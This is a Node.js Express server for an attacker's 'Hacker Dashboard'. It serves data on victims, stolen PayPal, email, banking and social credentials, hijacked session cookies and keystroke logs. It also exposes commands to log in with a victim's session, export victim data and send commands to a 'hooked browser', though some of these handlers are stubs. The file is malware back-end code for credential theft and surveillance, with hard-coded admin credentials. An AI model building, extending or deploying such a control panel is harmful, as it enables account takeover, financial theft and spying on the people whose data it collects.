const express = require('express');
const path = require('path');
const fs = require('fs');
const WebSocket = require('ws');

class DashboardServer {
    constructor(port = 5001) {  // Changed default port to 5001
        this.port = port;
        this.app = express();
        this.wss = new WebSocket.Server({ noServer: true });
        this.dataDir = path.join(__dirname, '../../data-storage');
        
        this.setupExpress();
        this.setupWebSocket();
        this.setupRoutes();
    }
    
    setupExpress() {
        // Add CORS middleware
        this.app.use((req, res, next) => {
            res.header('Access-Control-Allow-Origin', '*');
            res.header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
            res.header('Access-Control-Allow-Headers', 'Origin, X-Requested-With, Content-Type, Accept, Authorization');
            if (req.method === 'OPTIONS') {
                return res.sendStatus(200);
            }
            next();
        });
        
        this.app.use(express.static(path.join(__dirname, '.')));
        this.app.use(express.json());
        
        // Basic authentication middleware
        this.app.use((req, res, next) => {
            const auth = req.headers.authorization;
            if (!auth || !this.authenticate(auth)) {
                res.setHeader('WWW-Authenticate', 'Basic realm="Hacker Dashboard"');
                return res.status(401).send('Authentication required');
            }
            next();
        });
    }
    
    authenticate(authHeader) {
        // Simple hardcoded credentials - should be improved in production
        const credentials = Buffer.from(authHeader.split(' ')[1], 'base64').toString();
        return credentials === 'admin:password123';
    }
    
    setupWebSocket() {
        this.wss.on('connection', (ws) => {
            console.log('📊 New dashboard client connected');
            
            // Send initial data
            this.sendInitialData(ws);
            
            ws.on('close', () => {
                console.log('📊 Dashboard client disconnected');
            });
        });
    }
    
    setupRoutes() {
        this.app.get('/', (req, res) => {
            res.sendFile(path.join(__dirname, 'dashboard.html'));
        });
        
        this.app.get('/api/dashboard-data', (req, res) => {
            const dashboardData = this.getDashboardData();
            res.json(dashboardData);
        });
        
        this.app.get('/api/victims', (req, res) => {
            const victims = this.getVictimsData();
            res.json(victims);
        });
        
        this.app.get('/api/victim/:id', (req, res) => {
            const victim = this.getVictimData(req.params.id);
            res.json(victim);
        });
        
        this.app.get('/api/credentials', (req, res) => {
            const credentials = this.getCredentialsData();
            res.json(credentials);
        });
        
        this.app.get('/api/sessions', (req, res) => {
            const sessions = this.getSessionsData();
            res.json(sessions);
        });
        
        this.app.get('/api/alerts', (req, res) => {
            const alerts = this.getAlertsData();
            res.json(alerts);
        });
        
        this.app.post('/api/execute-command', (req, res) => {
            this.executeCommand(req.body, res);
        });
    }
    
    getDashboardData() {
        try {
            const activeVictims = JSON.parse(
                fs.readFileSync(path.join(this.dataDir, 'victims/active.json'), 'utf8')
            );
            
            const credentials = JSON.parse(
                fs.readFileSync(path.join(this.dataDir, 'credentials/paypal.json'), 'utf8')
            );
            
            const alerts = JSON.parse(
                fs.readFileSync(path.join(this.dataDir, 'alerts/active-alerts.json'), 'utf8')
            );
            
            const sessions = JSON.parse(
                fs.readFileSync(path.join(this.dataDir, 'sessions/active-cookies.json'), 'utf8')
            );
            
            return {
                stats: {
                    activeVictims: activeVictims.length,
                    totalCredentials: credentials.length,
                    activeAlerts: alerts.length,
                    activeSessions: Object.keys(sessions).length,
                    lastUpdate: new Date().toISOString()
                },
                recentActivity: alerts.slice(-10),
                activeVictims: activeVictims.slice(-5)
            };
        } catch (error) {
            return {
                stats: { activeVictims: 0, totalCredentials: 0, activeAlerts: 0, activeSessions: 0 },
                recentActivity: [],
                activeVictims: []
            };
        }
    }
    
    getVictimsData() {
        try {
            const activeFile = path.join(this.dataDir, 'victims/active.json');
            let victims = JSON.parse(fs.readFileSync(activeFile, 'utf8'));
            
            // Enhance with individual victim data
            victims = victims.map(victim => {
                try {
                    const victimFile = path.join(this.dataDir, `victims/${victim.victimId}.json`);
                    if (fs.existsSync(victimFile)) {
                        const victimData = JSON.parse(fs.readFileSync(victimFile, 'utf8'));
                        return { ...victim, ...victimData };
                    }
                } catch (error) {
                    // Skip if file doesn't exist or is corrupt
                }
                return victim;
            });
            
            return victims;
        } catch (error) {
            return [];
        }
    }
    
    getVictimData(victimId) {
        try {
            // Get basic victim info
            const activeFile = path.join(this.dataDir, 'victims/active.json');
            const activeVictims = JSON.parse(fs.readFileSync(activeFile, 'utf8'));
            const victim = activeVictims.find(v => v.victimId === victimId);
            
            if (!victim) return null;
            
            // Get detailed victim data
            const victimFile = path.join(this.dataDir, `victims/${victimId}.json`);
            let victimData = {};
            if (fs.existsSync(victimFile)) {
                victimData = JSON.parse(fs.readFileSync(victimFile, 'utf8'));
            }
            
            // Get keystrokes
            const keystrokesFile = path.join(this.dataDir, `surveillance/keystrokes/${victimId}.json`);
            let keystrokes = { keystrokes: [] };
            if (fs.existsSync(keystrokesFile)) {
                keystrokes = JSON.parse(fs.readFileSync(keystrokesFile, 'utf8'));
            }
            
            // Get sessions
            const sessionsFile = path.join(this.dataDir, `sessions/${victimId}.json`);
            let sessions = {};
            if (fs.existsSync(sessionsFile)) {
                sessions = JSON.parse(fs.readFileSync(sessionsFile, 'utf8'));
            }
            
            return {
                ...victim,
                ...victimData,
                keystrokes: keystrokes.keystrokes || [],
                sessions: sessions
            };
        } catch (error) {
            return null;
        }
    }
    
    getCredentialsData() {
        try {
            const files = ['paypal.json', 'email.json', 'banking.json', 'social.json'];
            const allCredentials = [];
            
            files.forEach(file => {
                try {
                    const filePath = path.join(this.dataDir, 'credentials', file);
                    if (fs.existsSync(filePath)) {
                        const credentials = JSON.parse(fs.readFileSync(filePath, 'utf8'));
                        allCredentials.push(...credentials);
                    }
                } catch (error) {
                    // Skip corrupt files
                }
            });
            
            return allCredentials;
        } catch (error) {
            return [];
        }
    }
    
    getSessionsData() {
        try {
            const sessionsFile = path.join(this.dataDir, 'sessions/active-cookies.json');
            return JSON.parse(fs.readFileSync(sessionsFile, 'utf8'));
        } catch (error) {
            return {};
        }
    }
    
    getAlertsData() {
        try {
            const alertsFile = path.join(this.dataDir, 'alerts/active-alerts.json');
            return JSON.parse(fs.readFileSync(alertsFile, 'utf8'));
        } catch (error) {
            return [];
        }
    }
    
    executeCommand(command, res) {
        const { type, victimId, data } = command;
        
        switch (type) {
            case 'login_with_session':
                this.loginWithSession(victimId, data, res);
                break;
            case 'export_data':
                this.exportVictimData(victimId, res);
                break;
            case 'send_command':
                this.sendCommandToVictim(victimId, data, res);
                break;
            default:
                res.status(400).json({ error: 'Unknown command type' });
        }
    }
    
    loginWithSession(victimId, sessionData, res) {
        // This would integrate with session replay tools
        console.log(`🔐 Attempting to login with session for ${victimId}`);
        res.json({ success: true, message: 'Login command sent' });
    }
    
    exportVictimData(victimId, res) {
        try {
            const victimData = this.getVictimData(victimId);
            res.json({
                success: true,
                data: victimData,
                filename: `victim_${victimId}_${Date.now()}.json`
            });
        } catch (error) {
            res.status(500).json({ error: 'Export failed' });
        }
    }
    
    sendCommandToVictim(victimId, command, res) {
        // This would send commands to the victim's hooked browser
        console.log(`📡 Sending command to ${victimId}:`, command);
        res.json({ success: true, message: 'Command sent' });
    }
    
    sendInitialData(ws) {
        const data = this.getDashboardData();
        ws.send(JSON.stringify({
            type: 'initial_data',
            data: data
        }));
    }
    
    broadcastToDashboards(message) {
        this.wss.clients.forEach(client => {
            if (client.readyState === WebSocket.OPEN) {
                client.send(JSON.stringify(message));
            }
        });
    }
    
    start() {
        const server = this.app.listen(this.port, () => {
            console.log(`📊 Hacker dashboard running on port ${this.port}`);
            console.log(`🔐 Access at: http://localhost:${this.port}`);
            console.log(`📁 Credentials: admin / password123`);
        });
        
        // Attach WebSocket to HTTP server
        server.on('upgrade', (request, socket, head) => {
            this.wss.handleUpgrade(request, socket, head, (ws) => {
                this.wss.emit('connection', ws, request);
            });
        });
    }
}

// Start server if run directly
if (require.main === module) {
    const dashboard = new DashboardServer(5001); // Using port 5001
    dashboard.start();
}

module.exports = DashboardServer;